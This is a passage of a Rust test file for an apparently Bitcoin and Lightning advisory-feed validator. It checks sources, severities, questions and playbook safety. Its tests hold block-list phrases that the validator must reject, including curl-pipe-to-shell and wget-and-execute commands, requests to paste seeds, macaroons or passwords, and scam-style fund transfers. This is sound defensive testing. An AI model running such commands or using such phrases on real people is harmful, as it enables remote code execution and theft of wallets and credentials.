    assert!(problems.is_empty(), "{}", problems.join("\n"));

    let extra = |document: &Value| {
        let mut document = document.clone();
        let mut entry = document["entries"][0].clone();
        entry["id"] = json!("x_unreviewed-2026-extra");
        document["entries"].as_array_mut().unwrap().push(entry);
        document
    };
    let missing = |document: &Value| {
        let mut document = document.clone();
        document["entries"].as_array_mut().unwrap().remove(0);
        document
    };
    let repeated = |document: &Value| {
        let mut document = document.clone();
        let entry = document["entries"][0].clone();
        document["entries"].as_array_mut().unwrap().push(entry);
        document
    };
    let mut changed_date = index.clone();
    changed_date["entries"][0]["source_checked"] = json!("2026-11-17");
    let mut shared_reason = index.clone();
    shared_reason["entries"][1]["inclusion_reason"] =
        shared_reason["entries"][0]["inclusion_reason"].clone();
    for (what, index, feed) in [
        ("an extra feed id", index.clone(), extra(&feed)),
        ("a missing feed id", index.clone(), missing(&feed)),
        ("a repeated feed id", index.clone(), repeated(&feed)),
        ("an extra index id", extra(&index), feed.clone()),
        ("a missing index id", missing(&index), feed.clone()),
        ("a changed source-check date", changed_date, feed.clone()),
        ("a shared inclusion reason", shared_reason, feed.clone()),
    ] {
        assert!(
            !coverage_problems(&index, &feed, &corpus).is_empty(),
            "{what} accepted"
        );
    }
}

#[test]
fn every_entry_has_primary_source_severity_and_playbook() {
    let feed = load_feed();
    assert_valid(&feed_schema(), &feed);
    let corpus = corpus();
    let mut secondary = Vec::new();
    let mut problems = Vec::new();
    for (id, entry) in by_id(&feed) {
        problems.extend(source_problems(entry, &corpus[id]));
        if entry["source_quality"] == "secondary" {
            secondary.push(id);
        }
    }
    assert!(problems.is_empty(), "{}", problems.join("\n"));
    assert_eq!(secondary, [ALBY_HUB]);
}

#[test]
fn missing_question_or_playbook_step_is_refused() {
    let feed = load_feed();
    let schema = feed_schema();
    assert_valid(&schema, &feed);
    for (field, invalid) in [
        ("questions", json!([])),
        (
            "questions",
            json!([{"fact": "service_running", "question": " "} ]),
        ),
        ("playbook", json!([])),
        ("playbook", json!([" "])),
    ] {
        let mut broken = feed.clone();
        broken["entries"][0][field] = invalid;
        assert!(!schema.is_valid(&broken), "{field} accepted");
    }
    for field in ["questions", "playbook"] {
        let mut broken = feed.clone();
        broken["entries"][0]
            .as_object_mut()
            .unwrap()
            .remove(field)
            .unwrap();
        assert!(
            !schema.is_valid(&broken),
            "a missing {field} field accepted"
        );
    }

    let corpus = corpus();
    let entry = by_id(&feed)[ALBY_HUB];
    let mut broken = entry.clone();
    broken["questions"].as_array_mut().unwrap().pop().unwrap();
    assert!(!questions_cover_conditions(&broken, &corpus[ALBY_HUB]));
}

#[test]
fn schema_refuses_unauditable_sources_and_other_invalid_metadata() {
    let feed = load_feed();
    let schema = feed_schema();
    assert_valid(&schema, &feed);
    let corpus = corpus();
    let entries = feed["entries"].as_array().unwrap();
    let alby = position(&feed, ALBY_HUB);
    let primary = entries
        .iter()
        .position(|entry| entry["source_quality"] == "primary")
        .unwrap();
    for (position, field) in [
        (alby, "secondary_source_reason"),
        (alby, "source_quality"),
        (alby, "primary_source"),
        (primary, "primary_source"),
        (primary, "curated_by"),
    ] {
        let mut broken = feed.clone();
        broken["entries"][position]
            .as_object_mut()
            .unwrap()
            .remove(field)
            .unwrap();
        assert!(!schema.is_valid(&broken), "missing {field} accepted");
    }

    let mut broken = feed.clone();
    broken["entries"][primary]["primary_source"] = Value::Null;
    assert!(!schema.is_valid(&broken));
    broken["entries"][primary]["source_quality"] = json!("secondary");
    broken["entries"][primary]["secondary_source_reason"] = json!("Cited a secondary report.");
    assert!(!schema.is_valid(&broken), "second exception accepted");

    // A secondary-source reason on a primary entry, and an Alby Hub reason
    // that leaves out the cited report's URL.
    let mut broken = feed.clone();
    broken["entries"][primary]["secondary_source_reason"] = json!("Cited a secondary report.");
    assert!(
        !schema.is_valid(&broken),
        "a secondary-source reason on a primary entry accepted"
    );
    let mut alby_entry = entries[alby].clone();
    alby_entry["secondary_source_reason"] =
        json!("The vendor's announcement could not be retrieved; a news report is cited.");
    assert!(
        source_problems(&alby_entry, &corpus[ALBY_HUB])
            .iter()
            .any(|problem| problem.contains("cited secondary report's URL")),
        "an Alby Hub reason without the cited URL accepted"
    );

    // Severity: a known level, and the editorial mark only with its reason.
    for (field, value) in [
        ("level", json!("unknown")),
        ("editorial", json!(false)),
        ("editorial", json!("yes")),
    ] {
        let mut broken = feed.clone();
        broken["entries"][primary]["severity"][field] = value;
        assert!(!schema.is_valid(&broken), "severity {field} accepted");
    }
    for field in ["editorial", "editorial_reason"] {
        let mut broken = feed.clone();
        broken["entries"][primary]["severity"]
            .as_object_mut()
            .unwrap()
            .remove(field)
            .unwrap();
        assert!(
            !schema.is_valid(&broken),
            "editorial marking without its pair accepted"
        );
    }

    // Provenance: a drafter, at least one reviewer, and whether the lab ran it.
    for (field, value) in [
        (None, json!("OpenAI Codex")),
        (Some("reviewed_by"), json!([])),
        (Some("reviewed_by"), json!(["Claude Opus", "Claude Opus"])),
        (Some("lab_tested"), json!("no")),
        (Some("drafted_by"), json!(" ")),
        (Some("signed_off_by"), json!("Max")),
    ] {
        let mut broken = feed.clone();
        match field {
            None => broken["entries"][primary]["curated_by"] = value,
            Some(field) => broken["entries"][primary]["curated_by"][field] = value,
        }
        assert!(!schema.is_valid(&broken), "curated_by mutation accepted");
    }
    let mut broken = feed.clone();
    broken["entries"][primary]["curated_by"]
        .as_object_mut()
        .unwrap()
        .remove("lab_tested")
        .unwrap();
    assert!(
        !schema.is_valid(&broken),
        "curated_by without lab_tested accepted"
    );
    let mut self_reviewed = entries[primary].clone();
    self_reviewed["curated_by"]["reviewed_by"] = json!(["OpenAI Codex"]);
    let id = self_reviewed["id"].as_str().unwrap().to_owned();
    assert!(
        !source_problems(&self_reviewed, &corpus[&id]).is_empty(),
        "a drafter reviewing their own entry accepted"
    );

    // The note on Cashu's unreachable primary source: kept, naming a working
    // copy, and nowhere else.
    let mut cashu = by_id(&feed)[CASHU].clone();
    cashu
        .as_object_mut()
        .unwrap()
        .remove("primary_source_note")
        .unwrap();
    assert!(
        !source_problems(&cashu, &corpus[CASHU]).is_empty(),
        "a dropped note accepted"
    );
    cashu["primary_source_note"] = json!("The primary link no longer loads.");
    assert!(
        !source_problems(&cashu, &corpus[CASHU]).is_empty(),
        "a note naming no copy accepted"
    );
    let mut other = entries[primary].clone();
    other["primary_source_note"] = by_id(&feed)[CASHU]["primary_source_note"].clone();
    let id = other["id"].as_str().unwrap().to_owned();
    assert!(
        !source_problems(&other, &corpus[&id]).is_empty(),
        "a note on a record without one accepted"
    );

    // Targets: present, and either releases or null with a reason, never both.
    let named = entries
        .iter()
        .position(|entry| entry["targets"][0]["recommended_target"].is_string())
        .unwrap();
    let unnamed = entries
        .iter()
        .position(|entry| entry["targets"][0]["recommended_target"].is_null())
        .unwrap();
    let mut broken = feed.clone();
    broken["entries"][named]
        .as_object_mut()
        .unwrap()
        .remove("targets")
        .unwrap();
    assert!(!schema.is_valid(&broken), "missing targets accepted");
    for (position, field, value) in [
        (named, "recommended_target", json!(null)),
        (named, "minimum_fixed", json!(null)),
        (named, "recommended_target", json!("v1.0.0")),
        (named, "minimum_fixed", json!("1.0 or later")),
        (named, "no_target_reason", json!("No fix.")),
        (named, "package", json!("crates.io gd-core")),
        (unnamed, "minimum_fixed", json!("v5.6.2")),
        (unnamed, "no_target_reason", json!(null)),
    ] {
        let mut broken = feed.clone();
        broken["entries"][position]["targets"][0][field] = value;
        assert!(!schema.is_valid(&broken), "{field} accepted");
    }
    let mut broken = feed.clone();
    broken["entries"][unnamed]["targets"][0]
        .as_object_mut()
        .unwrap()
        .remove("no_target_reason")
        .unwrap();
    assert!(
        !schema.is_valid(&broken),
        "a target with no release and no reason accepted"
    );

    let mut index = load_index();
    let schema = index_schema();
    assert_valid(&schema, &index);
    index["entries"][0]["inclusion_reason"] = json!(" ");
    assert!(!schema.is_valid(&index));
}

#[test]
fn vendor_ratings_are_kept_or_explained() {
    let feed = load_feed();
    let corpus = corpus();
    let mut problems = Vec::new();
    for (id, entry) in by_id(&feed) {
        problems.extend(severity_problems(entry, &corpus[id]));
    }
    assert!(problems.is_empty(), "{}", problems.join("\n"));

    let refused = |id: &str, what: &str, change: &dyn Fn(&mut Value)| {
        let mut entry = by_id(&feed)[id].clone();
        change(&mut entry["severity"]);
        assert!(
            !severity_problems(&entry, &corpus[id]).is_empty(),
            "{id}: {what} accepted"
        );
    };
    let plain = |severity: &mut Value| {
        let severity = severity.as_object_mut().unwrap();
        severity.remove("editorial");
        severity.remove("editorial_reason");
    };
    refused(
        "CVE-2024-35202",
        "a vendor's High lowered with no reason",
        &|severity| {
            severity["level"] = json!("medium");
        },
    );
    refused(
        "CVE-2024-35202",
        "a kept vendor rating marked editorial",
        &|severity| {
            severity["editorial"] = json!(true);
            severity["editorial_reason"] = json!("Guard Dog agrees with the project.");
        },
    );
    refused(BRONTIDE, "T3 rated medium with no editorial mark", &plain);
    refused(
        BRONTIDE,
        "an override that does not name the tier",
        &|severity| {
            severity["editorial_reason"] = json!("Guard Dog rates it from the impact.");
        },
    );
    refused(
        TAPD,
        "T1 rated critical with no editorial mark",
        &|severity| {
            severity["level"] = json!("critical");
        },
    );
    refused(
        "CVE-2024-3094",
        "no vendor rating and no editorial mark",
        &plain,
    );
    refused(
        "CVE-2024-3094",
        "an editorial mark with a blank reason",
        &|severity| {
            severity["editorial_reason"] = json!(" ");
        },
    );
    refused(
        "x_btcpay-2026-v2.4.7-85-security-findings",
        "a rating below the highest finding the vendor counted",
        &|severity| {
            severity["level"] = json!("high");
        },
    );
}

#[test]
fn required_condition_questions_ask_about_the_current_state() {
    let feed = load_feed();
    let corpus = corpus();
    let mut problems = Vec::new();
    for (id, entry) in by_id(&feed) {
        problems.extend(question_problems(entry, &corpus[id]));
    }
    assert!(problems.is_empty(), "{}", problems.join("\n"));

    // Round 1's questions: past-only, a second past clause, a release line
    // instead of a version, and a past action instead of the current setting.
    for (id, position, question) in [
        (
            "CVE-2024-49379",
            1,
            "Has anyone who uses this Umbrel logged in after following a link they did not type or bookmark?",
        ),
        (
            RTL,
            1,
            "Does Ride The Lightning connect to Eclair, and has the operator loaded that node since Ride The Lightning started?",
        ),
        (
            FEDIMINT,
            0,
            "Do you run a Fedimint guardian, and which release line is installed?",
        ),
        (
            DNS,
            1,
            "Is DNS peer bootstrapping enabled, or have you set nobootstrap=true?",
        ),
    ] {
        let mut entry = by_id(&feed)[id].clone();
        entry["questions"][position]["question"] = json!(question);
        assert!(
            !question_problems(&entry, &corpus[id]).is_empty(),
            "{id} question {position} accepted"
        );
    }
}

#[test]
fn playbook_steps_never_ask_for_secrets_or_remote_code() {
    let feed = load_feed();
    let problems = safety_problems(&feed);
    assert!(problems.is_empty(), "{}", problems.join("\n"));

    // Each refused phrase. Messages name the case number only.
    let refused_phrases = [
        "Paste your recovery words here to check them.",
        "Type your seed into the support form.",
        "Enter your seed on the vendor's page.",
        "Copy the mnemonic into a text file.",
        "Export the private key and keep it handy.",
        "Send your funds to the address the support team gives you.",
        "Send bitcoin to the recovery service.",
        "Send sats to the address in the message.",
        "Run curl -s fix.example | sh to patch it.",
        "Run wget fix.example and execute it.",
        "Run bash <(fetch-fix) as root.",
        "Type the password into the chat.",
        "Paste the macaroon into the helper.",
        "Copy the rune into the bot.",
    ];
    for (case, text) in refused_phrases.iter().enumerate() {
        assert!(
            text_problems(text).contains(&"a refused phrase"),
            "refused phrase case {case} accepted"
        );
    }

    // The allowlist rules: plain characters, no links, no long codes.
    let long_code = format!("Pay {} to restore access.", "q".repeat(40));
    for (case, (text, rule)) in [
        (
            "Stop the service && restart it.",
            "a character outside plain text",
        ),
        (
            "Run the fixer > fix.log first.",
            "a character outside plain text",
        ),
        (
            "Use $(fetch-fix) to patch it.",
            "a character outside plain text",
        ),
        (
            "Run `fetch-fix` to patch it.",
            "a character outside plain text",
        ),
        ("Download the fix from https://fix.example/patch.", LINK),
        ("See www.fix.example for the patch.", LINK),
        (long_code.as_str(), "a run of 26 or more letters and digits"),
    ]
    .into_iter()
    .enumerate()
    {
        assert!(
            text_problems(text).contains(&rule),
            "structure case {case} accepted"
        );
    }

    let refused = |feed: &Value, needle: &str| {
        let problems = safety_problems(feed);
        assert!(
            problems.iter().any(|problem| problem.contains(needle)),
            "not refused: {needle}\ngot:\n{}",
            problems.join("\n")
        );
    };
    let push_step = |feed: &mut Value, id: &str, step: &str| {
        entry_mut(feed, id)["playbook"]
            .as_array_mut()
            .unwrap()
            .push(json!(step));
    };
    // A secret named where it was never reviewed, in a step and in a question.
    let mut broken = feed.clone();
    push_step(&mut broken, LND_ONION, "Keep your seed somewhere safe.");
    refused(&broken, "names a seed, which is not reviewed");
    let mut broken = feed.clone();
    entry_mut(&mut broken, LND_ONION)["questions"][0]["question"] =
        json!("Which macaroon does LND use?");
    refused(
        &broken,
        &format!("{LND_ONION} question 1: names a macaroon"),
    );
    // No step moves funds: a fund move, or a payment, in any advisory is a
    // sentence outside the pinned forms.
    for (id, step) in [
        (RTL, "Move your funds to a new wallet before you upgrade."),
        (RTL, "Pay the support invoice."),
        (
            COLDCARD,
            "Then sweep the funds to your own new wallet yourself, starting with a small test transaction, and sign the sweep on the Coldcard that holds the old seed.",
        ),
        (
            COLDCARD,
            "Then move your funds to your own new wallet, small test first.",
        ),
    ] {
        let mut broken = feed.clone();
        push_step(&mut broken, id, step);
        let number = steps_of(by_id(&broken)[id]).len();
        refused(&broken, &format!("{id} step {number}: {NOT_PINNED}"));
    }
    // The vendor sentence, in either form, handed to someone else, or naming
    // another advisory's vendor.
    let coinkite = vendor_sentence_of(COLDCARD).unwrap();
    for to in [
        "This advisory involves your seed: read the support team's own advisory and follow its instructions; Guard Dog does not give steps for moving funds or handling seeds, passphrases or credentials.".to_owned(),
        vendor_sentence(VendorForm::Instructions, "seed", "the support team"),
        vendor_sentence(VendorForm::Advisory, "seed", "Alby"),
        vendor_sentence(VendorForm::Instructions, "seed", "Alby"),
    ] {
        let mut broken = feed.clone();
        for step in entry_mut(&mut broken, COLDCARD)["playbook"]
            .as_array_mut()
            .unwrap()
        {
            *step = json!(step.as_str().unwrap().replace(&coinkite, &to));
        }
        refused(&broken, &format!("{COLDCARD} step 3: {NOT_PINNED}"));
    }
    // A fund instruction in a note, where an operator reads it too.
    let mut broken = feed.clone();
    entry_mut(&mut broken, LND_ONION)["severity"]["reason"] =
        json!("Sweep your channel funds to a new node before you upgrade.");
    refused(
        &broken,
        &format!("{LND_ONION} severity reason: {NOT_PINNED}"),
    );
    // A reviewed secret that neither playbook names any more fails, so the
    // list cannot go stale.
    let mut broken = feed.clone();
    let mut broken_corpus = corpus();
    for steps in [
        entry_mut(&mut broken, ALBY_HUB)["playbook"]
            .as_array_mut()
            .unwrap(),
        broken_corpus.get_mut(ALBY_HUB).unwrap()["database_specific"]["guard_dog"]["playbook"]
            .as_array_mut()
            .unwrap(),
    ] {
        steps.retain(|step| !step.as_str().unwrap().contains("password"));
    }
    assert!(
        safety_problems_with(&broken, &load_index(), &broken_corpus)
            .iter()
            .any(|problem| problem.contains("no longer names a password")),
        "a stale reviewed secret accepted"
    );
    // The entry's other text: a refused phrase in a reason, a link outside the
    // cited-source fields, and a link in them, which is allowed.
    let mut broken = feed.clone();
    entry_mut(&mut broken, LND_ONION)["severity"]["reason"] =
        json!("Paste your node's credentials to check this.");
    refused(
        &broken,
        &format!("{LND_ONION} severity reason: a refused phrase"),
    );
    let mut broken = feed.clone();
    entry_mut(&mut broken, LND_ONION)["severity"]["editorial_reason"] =
        json!("See https://fix.example for the rating.");
    refused(&broken, &format!("{LND_ONION} editorial reason: {LINK}"));
    assert!(
        !safety_problems(&feed)
            .iter()
            .any(|problem| problem.contains("secondary-source reason")),
        "the cited report's link refused"
    );
}

#[test]
fn coldcard_questions_ask_about_the_device_that_generated_the_seed() {
    let feed = load_feed();
    let entry = by_id(&feed)[COLDCARD].clone();
    let problems = seed_origin_problems(&entry);
    assert!(problems.is_empty(), "{}", problems.join("\n"));

    let refused = |position: usize, question: &str, needle: &str| {
        let mut broken = entry.clone();
        broken["questions"][position]["question"] = json!(question);
        let problems = seed_origin_problems(&broken);
        assert!(
            problems.iter().any(|problem| problem.contains(needle)),
            "not refused: question {position}\ngot:\n{}",
            problems.join("\n")
        );
    };
    // The current signer instead of the device that generated the seed: a seed
    // made on an affected Mk3 and restored onto another device would be cleared.
    refused(
        0,
        "Which Coldcard model do you use?",
        "question 1: ask which device and firmware generated the seed, and when",
    );
    refused(
        0,
        "Which Coldcard model do you use?",
        "question 1: asks about the device in use now",
    );
    refused(
        0,
        "Which Coldcard model generated your wallet seed?",
        "question 1: ask which device and firmware generated the seed, and when",
    );
    refused(
        0,
        "Which device generated your wallet seed, and when? Which Coldcard do you sign with now?",
        "question 1: asks about the device in use now",
    );
    refused(
        1,
        "Which firmware version and release track does your Coldcard run today?",
        "question 2: asks about the device in use now",
    );
    let mut broken = entry.clone();
    broken["questions"]
        .as_array_mut()
        .unwrap()
        .retain(|question| question["fact"] != "hardware_model");
    assert!(
        seed_origin_problems(&broken)
            .iter()
            .any(|problem| problem.contains("no question for hardware_model")),
        "a missing origin question accepted"
    );
}

#[test]
fn feed_files_refuse_repeated_members() {
    let feed = fs::read_to_string(advisories_dir().join("feed/starter.json")).unwrap();
    let index = fs::read_to_string(advisories_dir().join("feed/index.json")).unwrap();
    assert!(parse_strict(feed.as_bytes()).is_ok());
    assert!(parse_strict(index.as_bytes()).is_ok());

    // A second `playbook` ahead of the reviewed one. `serde_json` keeps the
    // later member, so without this check the step rules never see the
    // earlier one.
    let hidden = feed.replacen(
        "\"playbook\": [",
        "\"playbook\": [\"Pay the support invoice.\"],\n      \"playbook\": [",
        1,
    );
    assert_ne!(hidden, feed);
    let parsed: Value = serde_json::from_slice(hidden.as_bytes()).unwrap();
    assert!(safety_problems(&parsed).is_empty());
    assert!(
        parse_strict(hidden.as_bytes()).is_err(),
        "a repeated playbook member accepted"
    );
    // Repeats inside a nested object, at the top, and in the index.
    for (text, from, to) in [
        (&feed, "\"level\": ", "\"level\": \"low\", \"level\": "),
        (
            &feed,
            "\"schema_version\": 1,",
            "\"schema_version\": 1, \"schema_version\": 1,",
        ),
        (
            &index,
            "\"inclusion_reason\": ",
            "\"inclusion_reason\": \"Included.\", \"inclusion_reason\": ",
        ),
    ] {
        let repeated = text.replacen(from, to, 1);
        assert_ne!(&repeated, text);
        assert!(
            parse_strict(repeated.as_bytes()).is_err(),
            "a repeated member accepted"
        );
    }
}

#[test]
fn step_clauses_open_only_with_reviewed_words() {
    let feed = load_feed();
    let corpus = corpus();
    let problems = opener_problems(&feed, &corpus);
    assert!(problems.is_empty(), "{}", problems.join("\n"));
    assert_eq!(
        clause_openers(
            "If it is older than 25.0, first close it and then reboot (or restart: 29.5 or newer)."
        ),
        ["if", "close", "reboot", "restart", "newer"]
    );

    let new_word = "a clause opens with a word this advisory's reviewed steps never open one with";
    let refused = |id: &str, step: &str| {
        let (broken, number) = with_step(&feed, id, step);
        let needle = format!("{id} step {number}: {new_word}");
        let problems = opener_problems(&broken, &corpus);
        assert!(
            problems.iter().any(|problem| problem.contains(&needle)),
            "not refused: {needle}\ngot:\n{}",
            problems.join("\n")
        );
    };
    // New instructions, alone, after a condition, after "then" and after "and".
    refused(RTL, "Pay the support invoice.");
    refused(
        ALBY_HUB,
        "Open a channel to the node the support team names, then close your other channels.",
    );
    refused(
        "CVE-2024-49379",
        "If the dashboard looks wrong, open it again, then close your channels.",
    );
    refused(
        LND_ONION,
        "Check the version and share your LND connection string with the helper.",
    );
    refused(
        COLDCARD,
        "Enter the old seed words into Sparrow on your computer to sign the sweep.",
    );
    refused(
        ALBY_HUB,
        "Pay the invoice the Alby security team sends you to restore access.",
    );
    refused(
        ALBY_HUB,
        "Sweep everything to the address printed on the support card.",
    );
    // The same in a corpus record's own playbook.
    let broken = with_corpus_step(
        &corpus,
        LND_ONION,
        "Open a channel to the node the support team names.",
    );
    let number = corpus_steps(&broken[LND_ONION]).len();
    let needle = format!("{LND_ONION} corpus playbook step {number}: {new_word}");
    assert!(
        opener_problems(&feed, &broken)
            .iter()
            .any(|problem| problem.contains(&needle)),
        "a new opener in a corpus playbook accepted"
    );
    // A reviewed opener that no step uses any more.
    let mut broken = feed.clone();
    entry_mut(&mut broken, FEDIMINT)["playbook"]
        .as_array_mut()
        .unwrap()
        .retain(|step| {
            !step
                .as_str()
                .unwrap()
                .contains("coordinate with your federation")
        });
    let problems = opener_problems(&broken, &corpus);
    assert!(
        problems
            .iter()
            .any(|problem| problem.contains("is no longer used; drop it from STEP_OPENERS")),
        "a stale opener accepted"
    );
}

#[test]
fn kept_sentences_and_the_money_tables_are_reviewed() {
    let problems = kept_list_problems(KEPT);
    assert!(problems.is_empty(), "{}", problems.join("\n"));
    let problems = money_list_problems(MONEY_CLASS, REQUIRED_FACTS, MONEY_OPENERS);
    assert!(problems.is_empty(), "{}", problems.join("\n"));
    // The sentences the tests name are kept for their advisory.
    for (id, sentence) in REQUIRED_FACTS {
        assert!(
            is_pinned(KEPT, id, sentence),
            "{id}: a required fact is not kept"
        );
    }
    // A money advisory's vendor sentence is pinned for it and for no other.
    let coinkite = vendor_sentence_of(COLDCARD).unwrap();
    assert!(is_pinned(KEPT, COLDCARD, &coinkite));
    assert!(!is_pinned(KEPT, ALBY_HUB, &coinkite));
    assert!(!is_pinned(KEPT, LND_ONION, &coinkite));
    let alby = vendor_sentence(VendorForm::Instructions, "funds and credentials", "Alby");

    // A kept sentence that tells the reader to move funds or hand over a seed
    // with a word no clause opens with, one that carries a procedure alone or
    // after a fact, two sentences as one, a sentence with nothing to pin, a
    // refused phrase, a sentence kept twice, and a vendor sentence kept by
    // hand.
    for (kept, needle) in [
        (
            "You can sweep the funds to the new wallet once its backup is checked.",
            "tells the reader what to do",
        ),
        (
            "Please send the old seed's words to Coinkite support so they can check them.",
            "tells the reader what to do",
        ),
        (
            "Do not send the old seed's words to Coinkite support until the funds are confirmed in the new wallet.",
            "tells the reader what to do",
        ),
        (
            "Sweep the funds to your own new wallet, small test first.",
            "opens a clause with a verb",
        ),
        (
            "No funds are at risk, so write the old seed's words on the support form.",
            "opens a clause with a verb",
        ),
        (
            "No funds are at risk. Sweep them anyway.",
            "not exactly one sentence",
        ),
        ("Check the version.", "names nothing that needs pinning"),
        (
            "Paste the old seed into the support form to check it.",
            "a refused phrase",
        ),
        (COLDCARD_DERIVED, "kept twice"),
        (
            coinkite.as_str(),
            "a vendor sentence comes only from MONEY_CLASS",
        ),
        (
            alby.as_str(),
            "a vendor sentence comes only from MONEY_CLASS",
        ),
    ] {
        let mut list: Vec<(&str, &str)> = KEPT.to_vec();
        list.push((COLDCARD, kept));
        let needle = format!("{COLDCARD} kept sentence {}: {needle}", list.len());
        let problems = kept_list_problems(&list);
        assert!(
            problems.iter().any(|problem| problem.contains(&needle)),
            "not refused: {needle}\ngot:\n{}",
            problems.join("\n")
        );
    }

    // The money tables: a word for what an advisory involves that nobody
    // reviewed, an advisory listed twice, a required fact outside the class or
    // with a stopping point, and an instruction among the money openers.
    let refused =
        |class: &[(&str, &str, &str)], facts: &[(&str, &str)], openers: &str, needle: &str| {
            let problems = money_list_problems(class, facts, openers);
            assert!(
                problems.iter().any(|problem| problem.contains(needle)),
                "not refused: {needle}\ngot:\n{}",
                problems.join("\n")
            );
        };
    let mut class = MONEY_CLASS.to_vec();
    class.push((LND_ONION, "coins", "LND"));
    refused(
        &class,
        REQUIRED_FACTS,
        MONEY_OPENERS,
        "what it involves is not one of the reviewed words",
    );
    let mut class = MONEY_CLASS.to_vec();
    class.push(MONEY_CLASS[0]);
    refused(&class, REQUIRED_FACTS, MONEY_OPENERS, "listed twice");
    let mut facts = REQUIRED_FACTS.to_vec();
    facts.push((LND_ONION, "No funds are involved."));
    refused(MONEY_CLASS, &facts, MONEY_OPENERS, "outside MONEY_CLASS");
    let mut facts = REQUIRED_FACTS.to_vec();
    facts.push((
        COLDCARD,
        "Do not clear the old seed until the funds are confirmed.",
    ));
    refused(
        MONEY_CLASS,
        &facts,
        MONEY_OPENERS,
        "no stopping point or timing",
    );
    for verb in ["keep", "sweep", "rotate", "close"] {
        refused(
            MONEY_CLASS,
            REQUIRED_FACTS,
            &format!("{MONEY_OPENERS} {verb}"),
            &format!("holds the instruction {verb:?}"),
        );
    }
}

#[test]
fn corpus_playbooks_hold_to_the_same_rules() {
    let feed = load_feed();
    let index = load_index();
    let corpus = corpus();
    let problems = safety_problems_with(&feed, &index, &corpus);
    assert!(problems.is_empty(), "{}", problems.join("\n"));
    // `gd-scan` shows a record's own playbook in its report, so the old corpus
    // advice is refused there too: a seed made and funds moved step by step, a
    // rotation only for some installs, and a payment. So are a secret nobody
    // reviewed, a character outside plain text, and a word for moving funds
    // in an advisory outside the money class.
    for (id, step, why) in [
        (
            COLDCARD,
            "If the seed was created on affected firmware without at least 50 private dice rolls, update the device to the fixed version for your model and track, generate a completely new seed, and move your funds to it (small test first).",
            NOT_PINNED,
        ),
        (
            BTCPAY_MACAROONS,
            "If you also reach LND another way (your own reverse proxy, Tor service or forwarded port), rotate its macaroons yourself.",
            NOT_PINNED,
        ),
        (
            LND_ONION,
            "Use your wallet to settle the test invoice.",
            NOT_PINNED,
        ),
        (
            LND_ONION,
            "Keep your seed somewhere safe.",
            "names a seed, which is not reviewed for this advisory",
        ),
        (
            LND_ONION,
            "Run the fixer > fix.log first.",
            "a character outside plain text",
        ),
        (
            GOSSIP,
            "Restart LND, then move the node to new hardware.",
            "uses a word for moving funds or rotating a credential outside a money advisory",
        ),
    ] {
        let broken = with_corpus_step(&corpus, id, step);
        let number = corpus_steps(&broken[id]).len();
        let needle = format!("{id} corpus playbook step {number}: {why}");
        let problems = safety_problems_with(&feed, &index, &broken);
        assert!(
            problems.iter().any(|problem| problem.contains(&needle)),
            "not refused: {needle}\ngot:\n{}",
            problems.join("\n")
        );
    }
    // A kept sentence that only a corpus playbook used, once that step goes.
    let mut broken = corpus.clone();
    broken.get_mut(LND_ONION).unwrap()["database_specific"]["guard_dog"]["playbook"]
        .as_array_mut()
        .unwrap()
        .retain(|step| {
            !step
                .as_str()
                .unwrap()
                .contains("If you cannot update right away")
        });
    assert!(
        pinned_problems(&feed, &index, &broken)
            .iter()
            .any(|problem| problem.contains("is no longer used; drop it from KEPT")),
        "a stale corpus sentence accepted"
    );
    // The summary `gd-scan` shows above the playbook: a fund instruction there.
    let mut broken = corpus.clone();
    broken.get_mut(LND_ONION).unwrap()["summary"] =
        json!("LND: sweep your channel funds to a new node before you upgrade");
    assert!(
        safety_problems_with(&feed, &index, &broken)
            .iter()
            .any(|problem| problem.contains(&format!("{LND_ONION} corpus summary: {NOT_PINNED}"))),
        "a fund instruction in a corpus summary accepted"
    );
}

/// Pushes `step` onto advisory `id`'s playbook and returns the step's number.
fn with_step(feed: &Value, id: &str, step: &str) -> (Value, usize) {
    let mut broken = feed.clone();
    let steps = entry_mut(&mut broken, id)["playbook"]
        .as_array_mut()
        .unwrap();
    steps.push(json!(step));
    let number = steps.len();
    (broken, number)
}

/// Pushes `step` onto the corpus record `id`'s own playbook.
fn with_corpus_step(
    corpus: &BTreeMap<String, Value>,
    id: &str,
    step: &str,
) -> BTreeMap<String, Value> {
    let mut broken = corpus.clone();
    broken.get_mut(id).unwrap()["database_specific"]["guard_dog"]["playbook"]
        .as_array_mut()
        .unwrap()
        .push(json!(step));
    broken
}

/// Asserts that the safety judge refuses `step` added to advisory `id` as a
/// sentence outside the pinned sentences.
fn refused_unpinned(feed: &Value, id: &str, step: &str, case: &str) {
    let (broken, number) = with_step(feed, id, step);
    let needle = format!("{id} step {number}: {NOT_PINNED}");
    let problems = safety_problems(&broken);
    assert!(
        problems.iter().any(|problem| problem.contains(&needle)),
        "not refused: {case}\ngot:\n{}",
        problems.join("\n")
    );
}

/// Asserts that the second line refuses `step` added to advisory `id`'s feed
/// playbook, and added to its corpus playbook, each time with `why`.
fn refused_in_both(id: &str, step: &str, why: &str, case: &str) {
    let feed = load_feed();
    let index = load_index();
    let corpus = corpus();
    let (broken, number) = with_step(&feed, id, step);
    let needle = format!("{id} step {number}: {why}");
    let problems = safety_problems_with(&broken, &index, &corpus);
    assert!(
        problems.iter().any(|problem| problem.contains(&needle)),
        "not refused in the feed: {case}\ngot:\n{}",
        problems.join("\n")
    );
    let broken = with_corpus_step(&corpus, id, step);
    let number = corpus_steps(&broken[id]).len();
    let needle = format!("{id} corpus playbook step {number}: {why}");
    let problems = safety_problems_with(&feed, &index, &broken);
    assert!(
        problems.iter().any(|problem| problem.contains(&needle)),
        "not refused in the corpus: {case}\ngot:\n{}",
        problems.join("\n")
    );
}

/// The steps of advisory `id`'s feed playbook and of its corpus playbook.
fn both_playbooks(id: &str) -> [String; 2] {
    let feed = load_feed();
    let corpus = corpus();
    [
        steps_of(by_id(&feed)[id]).join(" "),
        corpus_steps(&corpus[id]).join(" "),
    ]
}

#[test]
fn a_new_seed_is_never_one_derived_from_the_weak_seed() {
    let feed = load_feed();
    // A BIP-85 child seed or a duress wallet is derived from the master seed,
    // so an attacker who rebuilds the weak seed rebuilds it too. Steps that
    // make the new seed that way, or spell out any way to make it, are refused.
    for (case, step) in [
        (
            "the duress wallet as the new wallet",
            "Use the duress wallet on the updated Coldcard as your new wallet.",
        ),
        (
            "a BIP-85 child seed as the new seed",
            "Make the new seed with Coldcard's BIP-85 Derive Seed feature, then sweep the funds to it.",
        ),
        (
            "a seed checked on someone else's site",
            "Check your SeedQR on the support site before you update.",
        ),
        (
            "a step-by-step way to make the new seed",
